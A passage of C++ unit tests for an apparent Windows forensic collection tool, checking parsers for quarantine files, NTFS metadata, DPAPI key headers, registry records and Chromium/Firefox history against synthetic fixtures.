	check(!parseQuarantineEntry(shortFile, truncated), "quarantine entry: a part beyond the file accepted");

	// ResourceData: a 0x10-byte descriptor, then the length, then the content.
	std::vector<uint8_t> data(0x38 + 5, 0);
	data[8] = 0x10;
	data[0x10 + 0x1C] = 5;
	size_t offset = 0;
	uint64_t size = 0;
	check(quarantinedContent(data, data.size(), offset, size) && offset == 0x38 && size == 5, "ResourceData: content located");
	check(!quarantinedContent(data, data.size() - 1, offset, size), "ResourceData: a content beyond the file accepted");
	data[8] = 0xF0;
	check(!quarantinedContent(data, data.size(), offset, size), "ResourceData: a descriptor beyond the data accepted");
}

void zoneIdentifier() {
	ZoneIdentifier z;
	check(parseZoneIdentifier("[ZoneTransfer]\r\nZoneId=3\r\nReferrerUrl=https://a.invalid/\r\nHostUrl=https://a.invalid/x.exe\r\n", z)
	      && z.values.size() == 3 && z.values[0].first == L"ZoneId" && z.values[0].second == L"3"
	      && z.values[2].second == L"https://a.invalid/x.exe", "zone identifier: section header skipped, three values");
	ZoneIdentifier w;
	std::string wide("\xFF\xFE", 2);
	for (char c : std::string("[ZoneTransfer]\r\nZoneId=4\r\n")) { wide += c; wide += '\0'; }
	check(parseZoneIdentifier(wide, w) && w.values.size() == 1 && w.values[0].second == L"4", "zone identifier: UTF-16 content read");
	ZoneIdentifier e;
	check(!parseZoneIdentifier("[ZoneTransfer]\r\n", e), "zone identifier: a header alone is refused");
	check(zoneName(L"3") == L"Internet" && zoneName(L"0") == L"Local machine" && zoneName(L"7").empty() && zoneName(L"31").empty(),
	      "zone identifier: zone names, unknown ones empty");
}

void registryLot2() {
	// TrustRecords: a FILETIME, then the flag at the very end.
	std::vector<uint8_t> record;
	put64(record, 133280000000000000ULL);
	record.resize(20, 0);
	record.push_back(0xFF); record.push_back(0xFF); record.push_back(0xFF); record.push_back(0x7F);
	FILETIME t; bool macros = false;
	check(parseTrustRecord(record, t, macros) && macros && value(t) == 133280000000000000ULL, "trust record: macros enabled, date read");
	record[23] = 0x00;
	check(parseTrustRecord(record, t, macros) && !macros, "trust record: editing only, no macros");
	check(!parseTrustRecord(std::vector<uint8_t>(8, 0), t, macros), "trust record: too short refused");
	// Firewall rule: version, fields, a repeated field, empty trailing field.
	std::wstring version;
	const NameValues f = parseFirewallRule(L"v2.33|Action=Block|Active=TRUE|Dir=In|RA4=10.0.0.1|RA4=10.0.0.2|Name=WAC test|", version);
	check(version == L"v2.33" && f.size() == 6 && f[1].second == L"TRUE" && f[3].first == L"RA4" && f[4].first == L"RA4"
	      && f[5].second == L"WAC test", "firewall rule: version, six fields, the repeated one kept twice");
	// Certificate Blob: a first property, then 0x20; a length that lies.
	std::vector<uint8_t> blob;
	auto put32 = [&](uint32_t v) { for (int i = 0; i < 4; ++i) blob.push_back((uint8_t)(v >> (8 * i))); };
	put32(0x03); put32(1); put32(4); put32(0xDEADBEEF);
	put32(0x20); put32(1); put32(3); blob.push_back(0x30); blob.push_back(0x01); blob.push_back(0x00);
	size_t der = 0, size = 0;
	check(certificateInBlob(blob, der, size) && der == 28 && size == 3, "certificate blob: property 0x20 found after another");
	std::vector<uint8_t> lying = blob;
	lying[8] = 0xFF; lying[9] = 0xFF;
	check(!certificateInBlob(lying, der, size), "certificate blob: a length beyond the value refused");
}

/*! A self-relative descriptor: owner S-1-5-21-1-2-3-1001, a DACL of one ACE
 *  granting Everyone (S-1-1-0) full control, 0x001F01FF. */
std::vector<uint8_t> testDescriptor() {
	std::vector<uint8_t> d;
	auto put16 = [&](uint16_t v) { d.push_back((uint8_t)v); d.push_back((uint8_t)(v >> 8)); };
	auto put32 = [&](uint32_t v) { for (int i = 0; i < 4; ++i) d.push_back((uint8_t)(v >> (8 * i))); };
	d.push_back(1); d.push_back(0); put16(0x8004);         // revision, self-relative + DACL present
	put32(20); put32(0); put32(0); put32(48);               // owner, group, SACL, DACL offsets
	for (uint8_t c : { 1, 5, 0, 0, 0, 0, 0, 5 }) d.push_back(c);  // S-1-5-…, five sub-authorities
	for (uint32_t sub : { 21u, 1u, 2u, 3u, 1001u }) put32(sub);
	d.push_back(2); d.push_back(0); put16(28); put16(1); put16(0);  // ACL: revision, size, one ACE
	d.push_back(0); d.push_back(0); put16(20); put32(0x001F01FF);   // ACCESS_ALLOWED, size, mask
	for (uint8_t c : { 1, 1, 0, 0, 0, 0, 0, 1 }) d.push_back(c);  // S-1-1-0
	put32(0);
	return d;
}

/*! Writes an $SDS entry at `at`: hash, SecurityId, its offset, its length, the descriptor.
 *  @return the offset of the next entry, aligned on 16 bytes */
size_t putSdsEntry(std::vector<uint8_t>& sds, size_t at, uint32_t securityId, const std::vector<uint8_t>& sd) {
	std::vector<uint8_t> e;
	put64(e, 0);   // room for hash and SecurityId
	put64(e, at);
	const uint32_t length = (uint32_t)(20 + sd.size());
	for (int i = 0; i < 4; ++i) e.push_back((uint8_t)(length >> (8 * i)));
	const uint32_t hash = securityDescriptorHash(sd.data(), sd.size());
	for (int i = 0; i < 4; ++i) { e[i] = (uint8_t)(hash >> (8 * i)); e[4 + i] = (uint8_t)(securityId >> (8 * i)); }
	e.insert(e.end(), sd.begin(), sd.end());
	std::copy(e.begin(), e.end(), sds.begin() + at);
	return (at + e.size() + 15) / 16 * 16;
}

void securityDescriptors() {
	const size_t BLOCK = 0x40000;
	const std::vector<uint8_t> sd = testDescriptor();
	std::vector<uint8_t> sds(3 * BLOCK, 0);
	size_t next = putSdsEntry(sds, 0, 0x100, sd);
	next = putSdsEntry(sds, next, 0x101, sd);
	std::copy(sds.begin(), sds.begin() + BLOCK, sds.begin() + BLOCK);   // the mirror of block 0
	// A mirror holds copies whose recorded offset is their original's; this one
	// is consistent with its own place, and must be skipped all the same.
	putSdsEntry(sds, BLOCK, 0x999, sd);
	next = putSdsEntry(sds, 2 * BLOCK, 0x102, sd);
	next = putSdsEntry(sds, next, 0x100, sd);          // a SecurityId met again: kept once
	const size_t lying = next;
	putSdsEntry(sds, lying, 0x103, sd);
	sds[lying + 16] = 0xF0; sds[lying + 17] = 0xFF; sds[lying + 18] = 0xFF; sds[lying + 19] = 0xFF;  // a length past the block
	sds[0x60] ^= 1;                                    // entry 0x101: its stored hash damaged

	for (GuardSide side : { GuardSide::After, GuardSide::Before }) {
		GuardedCopy copy(sds, side);
		const std::vector<SecurityDescriptorEntry> e = parseSds(copy.data(), copy.size(), L"C:");
		check(e.size() == 3 && e[0].securityId == 0x100 && e[1].securityId == 0x101 && e[2].securityId == 0x102,
		      "sds: three descriptors, the mirror skipped, a repeated SecurityId kept once, the lying entry refused");
		check(e.size() == 3 && e[0].hashMatches && !e[1].hashMatches && e[2].hashMatches,
		      "sds: the stored hash checked against the descriptor's bytes");
		if (e.size() == 3) {
			const Json first = e[0].toJson();
			const Json* owner = first.find(L"Owner");
			const Json* dacl = first.find(L"Dacl");
			const Json* ace = dacl && dacl->members().size() == 1 ? &dacl->members()[0].second : nullptr;
			check(owner && owner->text() == L"S-1-5-21-1-2-3-1001" && ace && ace->find(L"Sid")
			      && ace->find(L"Sid")->text() == L"S-1-1-0" && ace->find(L"Mask")
			      && ace->find(L"Mask")->text() == L"0x001f01ff",
			      "sds: owner, ACE SID and mask decoded");
			const Json damaged = e[1].toJson();   // kept: a pointer into a temporary would dangle
			const Json* mismatch = damaged.find(L"HashMismatch");
			check(!first.find(L"HashMismatch") && mismatch && mismatch->text() == L"true",
			      "sds: HashMismatch emitted only for the damaged descriptor");
		}
	}
	// Truncated streams: never read past the bytes given.
	for (size_t size : { (size_t)0, (size_t)19, (size_t)0x70, BLOCK + 3 }) {
		GuardedCopy copy(std::vector<uint8_t>(sds.begin(), sds.begin() + size), GuardSide::After);
		const std::vector<SecurityDescriptorEntry> e = parseSds(copy.data(), copy.size(), L"C:");
		check(e.size() <= 2, "sds: a truncated stream read within its bytes");
	}
}

/*! An NTFS boot sector: 512-byte sectors, 8 per cluster, 1 KiB records
 *  (0xF6 = -10), one-cluster index blocks, serial 0x1122334455667788. */
std::vector<uint8_t> testBootSector() {
	std::vector<uint8_t> b(512, 0);
	std::memcpy(b.data() + 3, "NTFS    ", 8);
	b[0x0B] = 0x00; b[0x0C] = 0x02;   // 512
	b[0x0D] = 8;
	auto at64 = [&](size_t at, uint64_t v) { for (int i = 0; i < 8; ++i) b[at + i] = (uint8_t)(v >> (8 * i)); };
	at64(0x28, 125829119);
	at64(0x30, 786432);
	at64(0x38, 2);
	b[0x40] = 0xF6;
	b[0x44] = 1;
	at64(0x48, 0x1122334455667788ULL);
	b[0x1FE] = 0x55; b[0x1FF] = 0xAA;
	return b;
}

void ntfsVolumes() {
	const std::vector<uint8_t> sector = testBootSector();
	for (GuardSide side : { GuardSide::After, GuardSide::Before }) {
		GuardedCopy copy(sector, side);
		NtfsBootSector boot;
		check(parseNtfsBootSector(copy.data(), copy.size(), boot) && boot.bytesPerSector == 512
		      && boot.bytesPerCluster == 4096 && boot.totalSectors == 125829119 && boot.mftCluster == 786432
		      && boot.mftMirrorCluster == 2 && boot.bytesPerRecord == 1024 && boot.bytesPerIndexBlock == 4096
		      && boot.serialNumber == 0x1122334455667788ULL, "boot sector: geometry and serial read");
	}
	NtfsBootSector boot;
	std::vector<uint8_t> big = sector;
	big[0x0D] = 0xF8;                                   // 2^8 sectors: 128 KiB clusters
	check(parseNtfsBootSector(big.data(), big.size(), boot) && boot.bytesPerCluster == 131072,
	      "boot sector: a cluster count above 0x80 is a power of two");
	std::vector<uint8_t> unsigned_ = sector;
	unsigned_[0x1FF] = 0;
	check(!parseNtfsBootSector(unsigned_.data(), unsigned_.size(), boot), "boot sector: without 0x55AA refused");
	std::vector<uint8_t> fat = sector;
	std::memcpy(fat.data() + 3, "MSDOS5.0", 8);
	check(!parseNtfsBootSector(fat.data(), fat.size(), boot), "boot sector: another file system refused");
	std::vector<uint8_t> odd = sector;
	odd[0x0B] = 100; odd[0x0C] = 0;
	check(!parseNtfsBootSector(odd.data(), odd.size(), boot), "boot sector: a 100-byte sector refused");
	GuardedCopy truncated(std::vector<uint8_t>(sector.begin(), sector.begin() + 511), GuardSide::After);
	check(!parseNtfsBootSector(truncated.data(), truncated.size(), boot), "boot sector: 511 bytes refused, not read past");

	// $Max: maximum size, allocation delta, journal identifier (a FILETIME), lowest valid USN.
	std::vector<uint8_t> max;
	for (uint64_t v : { 33554432ULL, 8388608ULL, 0x01DB1C2D3E4F5061ULL, 1234567ULL }) put64(max, v);
	UsnJournalHeader header;
	check(parseUsnJournalHeader(max.data(), max.size(), header) && header.maximumSize == 33554432
	      && header.allocationDelta == 8388608 && header.journalId == 0x01DB1C2D3E4F5061ULL
	      && header.lowestValidUsn == 1234567, "usn $Max: the four fields read");
	check(!parseUsnJournalHeader(max.data(), 31, header), "usn $Max: 31 bytes refused");

	NtfsVolumeInfo info;
	info.volume = L"C:";
	parseNtfsBootSector(sector.data(), sector.size(), boot);
	info.boot = boot;
	parseUsnJournalHeader(max.data(), max.size(), header);
	info.journal = header;
	const Json o = info.toJson();
	const Json* serial = o.find(L"VolumeSerial");
	const Json* serial64 = o.find(L"VolumeSerial64");
	const Json* journal = o.find(L"UsnJournal");
	check(serial && serial->text() == L"55667788" && serial64 && serial64->text() == L"1122334455667788",
	      "ntfs volume: serial as Windows shows it (low 32 bits), and whole");
	check(journal && journal->find(L"UsnJournalId") && journal->find(L"UsnJournalId")->text() == L"01DB1C2D3E4F5061"
	      && journal->find(L"CreatedUtc"), "ntfs volume: journal identifier, and its date");
}

/*! A shortcut with a LinkInfo only: its target on a fixed volume of serial
 *  0x0A1B2C3D — a leading zero that must be kept, as Prefetch and
 *  ntfs_volumes.json write it. */
void shortcutVolumeSerial() {
	std::vector<uint8_t> lnk(76, 0);
	lnk[0] = 0x4C;
	const uint8_t CLSID[16] = { 0x01, 0x14, 0x02, 0, 0, 0, 0, 0, 0xC0, 0, 0, 0, 0, 0, 0, 0x46 };
	std::memcpy(lnk.data() + 4, CLSID, 16);
	lnk[20] = 0x02;                                    // HasLinkInfo
	auto put32 = [&](uint32_t v) { for (int i = 0; i < 4; ++i) lnk.push_back((uint8_t)(v >> (8 * i))); };
	const std::string path = "C:\\a.txt";
	const uint32_t volumeIdSize = 0x11, basePath = 0x1C + volumeIdSize;
	const uint32_t suffix = basePath + (uint32_t)path.size() + 1;
	put32(suffix + 1);                                 // LinkInfoSize
	put32(0x1C);                                       // LinkInfoHeaderSize
	put32(1);                                          // VolumeIDAndLocalBasePath
	put32(0x1C);                                       // VolumeIDOffset
	put32(basePath);                                   // LocalBasePathOffset
	put32(0);                                          // CommonNetworkRelativeLinkOffset
	put32(suffix);                                     // CommonPathSuffixOffset
	put32(volumeIdSize); put32(3); put32(0x0A1B2C3D); put32(0x10);   // VolumeID: size, fixed, serial, label offset
	lnk.push_back(0);                                  // empty label
	for (char c : path) lnk.push_back((uint8_t)c);
	lnk.push_back(0);
	lnk.push_back(0);                                  // empty suffix
	put32(0);                                          // terminal block
	RecentDoc doc(lnk.data(), lnk.size(), L"C:\\test.lnk", L"");
	check(doc.volumeSerial == L"0A1B2C3D", "shortcut: volume serial on eight digits, the leading zero kept");
}

/*! A master key file: version 2, its GUID, policy 5, blocks of 0xB0, 0x90,
 *  0x14 and no domain copy — zeros standing for the encrypted blocks. */
std::vector<uint8_t> testMasterKey(const std::wstring& guid) {
	std::vector<uint8_t> k;
	auto put32 = [&](uint32_t v) { for (int i = 0; i < 4; ++i) k.push_back((uint8_t)(v >> (8 * i))); };
	put32(2); put32(0); put32(0);
	for (wchar_t c : guid) { k.push_back((uint8_t)c); k.push_back((uint8_t)(c >> 8)); }
	put32(0); put32(0); put32(5);
	for (uint64_t length : { 0xB0ULL, 0x90ULL, 0x14ULL, 0ULL }) put64(k, length);
	k.resize(k.size() + 0xB0 + 0x90 + 0x14, 0);
	return k;
}

void dpapiMasterKeys() {
	const std::wstring guid = L"1b9c8e2a-4d3f-4a5b-9c6d-7e8f90a1b2c3";
	const std::vector<uint8_t> key = testMasterKey(guid);
	for (GuardSide side : { GuardSide::After, GuardSide::Before }) {
		GuardedCopy copy(key, side);
		DpapiMasterKeyHeader h;
		check(parseDpapiMasterKeyHeader(copy.data(), copy.size(), h) && h.version == 2 && h.guid == guid
		      && h.policy == 5 && h.masterKeyLength == 0xB0 && h.backupKeyLength == 0x90
		      && h.credHistLength == 0x14 && h.domainKeyLength == 0, "dpapi: header of a master key read");
	}
	DpapiMasterKeyHeader h;
	std::vector<uint8_t> lying = key;
	lying[0x78] = 0xFF;                                // a domain block beyond the file
	check(!parseDpapiMasterKeyHeader(lying.data(), lying.size(), h), "dpapi: block sizes beyond the file refused");
	std::vector<uint8_t> huge = key;
	for (int i = 0; i < 8; ++i) huge[0x60 + i] = 0xFF;  // a length near 2^64, which an addition would wrap
	check(!parseDpapiMasterKeyHeader(huge.data(), huge.size(), h), "dpapi: a wrapping block size refused");
	GuardedCopy truncated(std::vector<uint8_t>(key.begin(), key.begin() + 0x7F), GuardSide::After);
	check(!parseDpapiMasterKeyHeader(truncated.data(), truncated.size(), h), "dpapi: a header of 127 bytes refused");

	// Preferred: the GUID in binary form (mixed endianness), then the expiry.
	std::vector<uint8_t> preferred = { 0x2a, 0x8e, 0x9c, 0x1b, 0x3f, 0x4d, 0x5b, 0x4a,
	                                   0x9c, 0x6d, 0x7e, 0x8f, 0x90, 0xa1, 0xb2, 0xc3 };
	put64(preferred, 0x01DB000000000000ULL);
	std::wstring named;
	FILETIME expires = { 0 };
	check(parseDpapiPreferred(preferred.data(), preferred.size(), named, expires) && named == guid
	      && value(expires) == 0x01DB000000000000ULL, "dpapi: Preferred names the key as its file is named, with its expiry");
	check(!parseDpapiPreferred(preferred.data(), 23, named, expires), "dpapi: a Preferred of 23 bytes refused");
}

void userShellFolders() {
	const std::wstring profile = L"C:\\Users\\wac";
	check(resolveUserShellFolder(L"%USERPROFILE%\\OneDrive\\Desktop", profile) == L"C:\\Users\\wac\\OneDrive\\Desktop",
	      "user shell folders: %USERPROFILE% is the profile's path");
	check(resolveUserShellFolder(L"%userprofile%\\Desktop", profile) == L"C:\\Users\\wac\\Desktop",
	      "user shell folders: the variable's case ignored");
	check(resolveUserShellFolder(L"D:\\Data\\Desktop", profile) == L"D:\\Data\\Desktop",
	      "user shell folders: a path on another disk kept");
	check(resolveUserShellFolder(L"\\\\server\\share\\Desktop", profile).empty(),
	      "user shell folders: a share is not a local path");
	check(resolveUserShellFolder(L"%APPDATA%\\Desktop", profile).empty(),
	      "user shell folders: another user variable is not guessed");
}

/*! A browser's database as a running browser leaves it: write-ahead log
 *  mode, the last rows only in the -wal, the writer still open. Read through
 *  SqliteDatabase, the rows of the log must come back, and neither the
 *  database nor its log may change. */
void sqliteReader() {
	const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-sqlite-test";
	std::error_code ec;
	std::filesystem::remove_all(root, ec);
	std::filesystem::create_directories(root / L"exhibit", ec);
	conf._outputDir = (root / L"output").wstring();
	const std::filesystem::path db = root / L"exhibit" / L"History";

	sqlite3* writer = nullptr;
	check(sqlite3_open_v2(encodeText(db.wstring()).c_str(), &writer, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nullptr) == SQLITE_OK,
	      "sqlite: the test database created");
	sqlite3_exec(writer, "PRAGMA journal_mode=WAL; PRAGMA wal_autocheckpoint=0;"
	                     "CREATE TABLE urls(id INTEGER PRIMARY KEY, url TEXT, title TEXT, last_visit_time INTEGER, favicon BLOB);"
	                     "INSERT INTO urls VALUES(1, 'https://example.org/', 'Exemple été', 13370000000000000, x'00FF10');"
	                     "INSERT INTO urls VALUES(2, 'https://wac.invalid/a', NULL, 13380000000000000, NULL);",
	             nullptr, nullptr, nullptr);
	check(std::filesystem::exists(db.wstring() + L"-wal") && std::filesystem::file_size(db.wstring() + L"-wal") > 0,
	      "sqlite: the rows are in the write-ahead log, as a running browser leaves them");
	const std::wstring dbBefore = sha256OfFile(db.wstring()), walBefore = sha256OfFile(db.wstring() + L"-wal");
	{
		SqliteDatabase reader;
		check(reader.open(db.wstring()) == ERROR_SUCCESS, "sqlite: opened on its private copy");
		check(reader.hasTable("urls") && !reader.hasTable("visits"), "sqlite: tables told apart");
		std::vector<std::wstring> urls, titles;
		std::vector<int64_t> times;
		std::vector<std::vector<uint8_t>> blobs;
		std::vector<bool> nullTitles;
		check(reader.query("SELECT url, title, last_visit_time, favicon FROM urls ORDER BY id", [&](const SqliteRow& r) {
			urls.push_back(r.text(0)); titles.push_back(r.text(1)); nullTitles.push_back(r.isNull(1));
			times.push_back(r.integer(2)); blobs.push_back(r.blob(3)); }) == ERROR_SUCCESS,
		      "sqlite: query run");
		check(urls.size() == 2 && urls[0] == L"https://example.org/" && titles[0] == L"Exemple \u00e9t\u00e9"
		      && times[1] == 13380000000000000LL && nullTitles[1] && !nullTitles[0]
		      && blobs[0] == std::vector<uint8_t>({ 0x00, 0xFF, 0x10 }) && blobs[1].empty(),
		      "sqlite: the log's rows read, UTF-8 text, integer, NULL and BLOB");
		check(reader.query("SELECT missing_column FROM urls", [](const SqliteRow&) {}) == HRESULT_FROM_WIN32(ERROR_INVALID_DATA),
		      "sqlite: a query on another schema refused, not crashing");
	}
	check(sha256OfFile(db.wstring()) == dbBefore && sha256OfFile(db.wstring() + L"-wal") == walBefore,
	      "sqlite: the database and its log unchanged by the reading");
	check(!std::filesystem::exists(std::filesystem::path(conf._outputDir) / L"working" / L"sqlite-copies" / L"1"),
	      "sqlite: the private copy deleted when closed");
	sqlite3_close(writer);   // only now: closing it checkpoints the log into the database

	/* A run interrupted leaves its private copies: the folders are numbered
	   from 1 again at the next run. Left as they were, the stale copy was
	   kept (no overwrite: "copy failed") and a stale -wal was replayed into
	   the database copied beside it. */
	const std::filesystem::path copies = std::filesystem::path(conf._outputDir) / L"working" / L"sqlite-copies";
	for (int n = 1; n <= 64; ++n) {
		std::filesystem::create_directories(copies / std::to_wstring(n), ec);
		std::ofstream(copies / std::to_wstring(n) / L"History") << "stale copy of an interrupted run";
		std::ofstream(copies / std::to_wstring(n) / L"History-wal") << "stale log of another database";
	}
	{
		SqliteDatabase reader;
		int rows = -1;
		check(!std::filesystem::exists(db.wstring() + L"-wal") && reader.open(db.wstring()) == ERROR_SUCCESS
		      && reader.query("SELECT count(*) FROM urls", [&](const SqliteRow& r) { rows = (int)r.integer(0); }) == ERROR_SUCCESS
		      && rows == 2,
		      "sqlite: a copy folder left by an interrupted run emptied first, its stale copy and log not used");
	}

	std::ofstream(root / L"exhibit" / L"notadb") << "this is not an SQLite database, only text";
	SqliteDatabase notDatabase;
	check(notDatabase.open((root / L"exhibit" / L"notadb").wstring()) == HRESULT_FROM_WIN32(ERROR_INVALID_DATA),
	      "sqlite: a file that is no database refused at the opening");
	std::filesystem::remove_all(root, ec);
}

//! @return the record of a type whose field `key` is `value`, or nullptr
const WebClientRecord* findRecord(const std::vector<WebClientRecord>& records, const wchar_t* type,
                                  const wchar_t* key, const std::wstring& value) {
	for (const WebClientRecord& r : records)
		if (r.type == type && r.fields.find(key) && r.fields.find(key)->text() == value) return &r;
	return nullptr;
}

//! @return a field's text, "" if absent
std::wstring field(const WebClientRecord* r, const wchar_t* key) {
	return r && r->fields.find(key) ? r->fields.find(key)->text() : L"";
}

/*! A Chromium History built here with Chromium's tables: a typed visit, a
 *  link from it, a download through a redirection, a search. */
void chromiumHistory() {
	check(transitionCore(1) == L"typed" && transitionCore(0x30000000 | 0) == L"link" && transitionCore(0x20) == L"32",
	      "chromium: transition core types, an unknown one as its number");
	check(transitionQualifiers(0x02000001 | 0x10000000 | 0x20000000) == L"from_address_bar, chain_start, chain_end"
	      && transitionQualifiers(0x00000100) == L"0x00000100" && transitionQualifiers(1).empty(),
	      "chromium: transition qualifiers, an unknown bit in hexadecimal");
	const FILETIME t = chromiumTime(13370000000000000LL);
	check(value(t) == 133700000000000000ULL && value(chromiumTime(0)) == 0 && value(chromiumTime(-5)) == 0,
	      "chromium: microseconds since 1601 made a FILETIME, 0 and negative are none");

	const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-history-test";
	std::error_code ec;
	std::filesystem::remove_all(root, ec);
	std::filesystem::create_directories(root, ec);
	conf._outputDir = (root / L"output").wstring();
	const std::filesystem::path db = root / L"History";
	sqlite3* writer = nullptr;
	sqlite3_open_v2(encodeText(db.wstring()).c_str(), &writer, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nullptr);
	sqlite3_exec(writer,
		"CREATE TABLE urls(id INTEGER PRIMARY KEY, url TEXT, title TEXT, visit_count INTEGER, typed_count INTEGER, last_visit_time INTEGER, hidden INTEGER);"
		"CREATE TABLE visits(id INTEGER PRIMARY KEY, url INTEGER, visit_time INTEGER, from_visit INTEGER, transition INTEGER, segment_id INTEGER, visit_duration INTEGER);"
		"CREATE TABLE downloads(id INTEGER PRIMARY KEY, guid TEXT, current_path TEXT, target_path TEXT, start_time INTEGER, received_bytes INTEGER, total_bytes INTEGER,"
		" state INTEGER, danger_type INTEGER, interrupt_reason INTEGER, hash BLOB, end_time INTEGER, opened INTEGER, last_access_time INTEGER, transient INTEGER,"
		" referrer TEXT, site_url TEXT, tab_url TEXT, tab_referrer_url TEXT, mime_type TEXT, original_mime_type TEXT);"
		"CREATE TABLE downloads_url_chains(id INTEGER, chain_index INTEGER, url TEXT);"
		"CREATE TABLE keyword_search_terms(keyword_id INTEGER, url_id INTEGER, term TEXT, normalized_term TEXT);"
		"INSERT INTO urls VALUES(1, 'https://search.invalid/?q=mimikatz', 'mimikatz - Recherche', 1, 0, 13370000000000000, 0);"
		"INSERT INTO urls VALUES(2, 'https://tools.invalid/get', 'Téléchargement', 1, 1, 13370000060000000, 0);"
		"INSERT INTO visits VALUES(10, 1, 13370000000000000, 0, 33554433, 0, 5000000);"   /* typed | from_address_bar */
		"INSERT INTO visits VALUES(11, 2, 13370000060000000, 10, 805306368, 0, 0);"        /* link | chain_start | chain_end */
		"INSERT INTO downloads VALUES(1, 'g-1', 'C:\\Users\\wac\\Downloads\\m.zip.crdownload', 'C:\\Users\\wac\\Downloads\\m.zip',"
		" 13370000070000000, 1024, 1024, 1, 0, 0, x'00112233445566778899AABBCCDDEEFF00112233445566778899AABBCCDDEEFF', 13370000080000000, 1, 0, 0,"
		" 'https://tools.invalid/get', 'https://tools.invalid/', 'https://tools.invalid/get', '', 'application/zip', 'application/zip');"
		"INSERT INTO downloads_url_chains VALUES(1, 1, 'https://cdn.invalid/m.zip');"
		"INSERT INTO downloads_url_chains VALUES(1, 0, 'https://tools.invalid/dl?id=7');"
		"INSERT INTO keyword_search_terms VALUES(2, 1, 'mimikatz', 'mimikatz');",
		nullptr, nullptr, nullptr);
	sqlite3_close(writer);

	WebClientRecord base;
	base.browser = L"Edge";
	base.browserProfile = L"Default";
	base.sid = L"S-1-5-21-1-2-3-1001";
	base.source = L"C:\\Users\\wac\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\History";
	std::vector<WebClientRecord> records;
	check(readChromiumHistory(db.wstring(), base, records) == ERROR_SUCCESS && records.size() == 6,
	      "chromium: 2 URLs, 2 visits, 1 download, 1 search term read");
	const WebClientRecord* typed = findRecord(records, L"Visit", L"Url", L"https://search.invalid/?q=mimikatz");
	check(field(typed, L"Transition") == L"typed" && field(typed, L"TransitionQualifiers") == L"from_address_bar"
	      && field(typed, L"VisitUtc") == timeToIso8601Utc(chromiumTime(13370000000000000LL)) && field(typed, L"DurationMicroseconds") == L"5000000"
	      && typed && !typed->fields.find(L"FromVisitId"), "chromium: the typed visit, its instant and duration");
	const WebClientRecord* link = findRecord(records, L"Visit", L"Url", L"https://tools.invalid/get");
	check(field(link, L"Transition") == L"link" && field(link, L"FromVisitId") == L"10"
	      && field(link, L"FromUrl") == L"https://search.invalid/?q=mimikatz" && field(link, L"Title") == L"T\u00e9l\u00e9chargement",
	      "chromium: the link visit names the visit it came from");
	const WebClientRecord* download = findRecord(records, L"Download", L"Guid", L"g-1");
	const Json* chain = download ? download->fields.find(L"UrlChain") : nullptr;
	check(field(download, L"Url") == L"https://cdn.invalid/m.zip" && chain && chain->members().size() == 2
	      && chain->members()[0].second.text() == L"https://tools.invalid/dl?id=7",
	      "chromium: the download's chain in its order, the final URL last");
	check(field(download, L"State") == L"complete" && field(download, L"Opened") == L"true" && field(download, L"DangerType") == L"0"
	      && field(download, L"CurrentPath") == L"C:\\Users\\wac\\Downloads\\m.zip.crdownload"
	      && field(download, L"SHA256") == L"00112233445566778899AABBCCDDEEFF00112233445566778899AABBCCDDEEFF"
	      && download && !download->fields.find(L"OriginalMimeType") && !download->fields.find(L"InterruptReason"),
	      "chromium: the download's state, paths, hash; equal or zero fields not emitted");
	check(findRecord(records, L"SearchTerm", L"Term", L"mimikatz") && !findRecord(records, L"SearchTerm", L"Term", L"mimikatz")->fields.find(L"NormalizedTerm"),
	      "chromium: the search term, its normalized form only when it differs");
	const Json whole = records[0].toJson();
	check(whole.find(L"Browser") && whole.find(L"Browser")->text() == L"Edge" && whole.find(L"SID") && whole.find(L"Source"),
	      "chromium: each record carries its browser, profile, SID and source");
	std::filesystem::remove_all(root, ec);
}

/*! Firefox's places.sqlite and formhistory.sqlite built here with Firefox's
 *  tables: a typed visit, a link from it, a download whose destination is a
 *  percent-encoded file URI, an address bar input, a search bar entry. */
void firefoxHistory() {
	check(firefoxVisitType(2) == L"typed" && firefoxVisitType(7) == L"download" && firefoxVisitType(0) == L"0"
	      && firefoxVisitType(10) == L"10", "firefox: visit types, an unknown one as its number");
	check(value(firefoxTime(1700000000000000LL)) == 133444736000000000ULL && value(firefoxTime(0)) == 0,
	      "firefox: microseconds since 1970 made a FILETIME");
	check(value(firefoxTime(1700000000000LL, FIREFOX_MILLISECONDS)) == 133444736000000000ULL
	      && value(firefoxTime(1700000000LL, FIREFOX_SECONDS)) == 133444736000000000ULL,
	      "firefox: milliseconds and seconds since 1970, the same instant");
	check(value(firefoxTime(INT64_MAX, FIREFOX_MILLISECONDS)) == 0 && value(firefoxTime(10000000000000LL, FIREFOX_SECONDS)) == 0,
	      "firefox: a count that would overflow once scaled gives no date");
	check(fileUriToPath(L"file:///C:/Users/wac/T%C3%A9l%C3%A9chargements/m%20k.zip") == L"C:\\Users\\wac\\T\u00e9l\u00e9chargements\\m k.zip"
	      && fileUriToPath(L"https://x.invalid/a") == L"https://x.invalid/a", "firefox: a file URI made a path, UTF-8 decoded");

	const std::filesystem::path root = std::filesystem::temp_directory_path() / L"wac-firefox-test";
	std::error_code ec;
	std::filesystem::remove_all(root, ec);
	std::filesystem::create_directories(root, ec);
	conf._outputDir = (root / L"output").wstring();
	sqlite3* writer = nullptr;
	sqlite3_open_v2(encodeText((root / L"places.sqlite").wstring()).c_str(), &writer, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nullptr);
	sqlite3_exec(writer,
		"CREATE TABLE moz_places(id INTEGER PRIMARY KEY, url TEXT, title TEXT, rev_host TEXT, visit_count INTEGER, hidden INTEGER, typed INTEGER, frecency INTEGER, last_visit_date INTEGER);"
		"CREATE TABLE moz_historyvisits(id INTEGER PRIMARY KEY, from_visit INTEGER, place_id INTEGER, visit_date INTEGER, visit_type INTEGER, session INTEGER);"
		"CREATE TABLE moz_anno_attributes(id INTEGER PRIMARY KEY, name TEXT);"
		"CREATE TABLE moz_annos(id INTEGER PRIMARY KEY, place_id INTEGER, anno_attribute_id INTEGER, content TEXT, flags INTEGER, expiration INTEGER, type INTEGER, dateAdded INTEGER, lastModified INTEGER);"
		"CREATE TABLE moz_inputhistory(place_id INTEGER, input TEXT, use_count REAL);"
		"INSERT INTO moz_places VALUES(1, 'https://search.invalid/?q=psexec', 'psexec', '', 1, 0, 1, 0, 1700000000000000);"
